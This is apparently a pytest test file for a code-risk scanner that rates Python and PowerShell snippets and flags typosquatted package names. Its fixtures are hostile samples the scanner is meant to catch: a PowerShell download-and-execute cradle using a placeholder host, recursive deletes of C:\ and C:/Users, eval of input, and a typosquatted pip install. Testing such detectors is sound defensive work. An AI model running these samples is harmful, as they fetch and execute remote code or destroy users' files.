import pytest

from citrusdesk.risk.codescan import scan_powershell, scan_python, typosquat
from tests.risk.conftest import needs_powershell

PY_RISKY = [
    ("import os\nos.system('del /s C:\\\\')", "medium"),
    ("import shutil\nshutil.rmtree('C:/Users')", "high"),
    ("eval(input())", "high"),
    ("import subprocess\nsubprocess.run('dir', shell=True)", "high"),
    ("from subprocess import Popen as P\nP(['cmd'])", "medium"),
    ("import ctypes\nctypes.windll.user32.MessageBoxW(0,'x','y',0)", "high"),
    ("import pickle\npickle.loads(b'')", "high"),
    ("import socket\ns = socket.socket()", "high"),
    ("API_KEY = 'sk-abcdefghijklmnopqrstuvwxyz123456'", "critical"),
    ("import subprocess\nsubprocess.run(['pip','install','reqeusts'])", "medium"),
    ("def broken(:\n  pass", "high"),
]
PY_SAFE = [
    "print(sum(range(10)))",
    "import json\nprint(json.dumps({'a': 1}))",
    "with open('out.txt', 'r') as f:\n    data = f.read()",
    "import math\nx = math.sqrt(2)",
]


@pytest.mark.parametrize(("code", "at_least"), PY_RISKY)
def test_python_risky(code, at_least):
    order = ["low", "medium", "high", "critical"]
    r = scan_python(code)
    assert order.index(r.level) >= order.index(at_least), (r.score, r.reasons)


@pytest.mark.parametrize("code", PY_SAFE)
def test_python_safe(code):
    assert scan_python(code).level == "low"


def test_typosquat():
    assert typosquat("reqeusts") == "requests"
    assert typosquat("nunpy") == "numpy"
    assert typosquat("requests") is None
    assert typosquat("my-own-package") is None


@needs_powershell
def test_powershell_script(helper):
    script = "$u = 'http://x/a.ps1'\n$c = (New-Object Net.WebClient).DownloadString($u)\nInvoke-Expression $c\n"
    assert scan_powershell(script, r"C:\work\proj", helper).level == "critical"
    assert scan_powershell("Get-ChildItem | Select-Object Name", r"C:\work\proj", helper).level == "low"
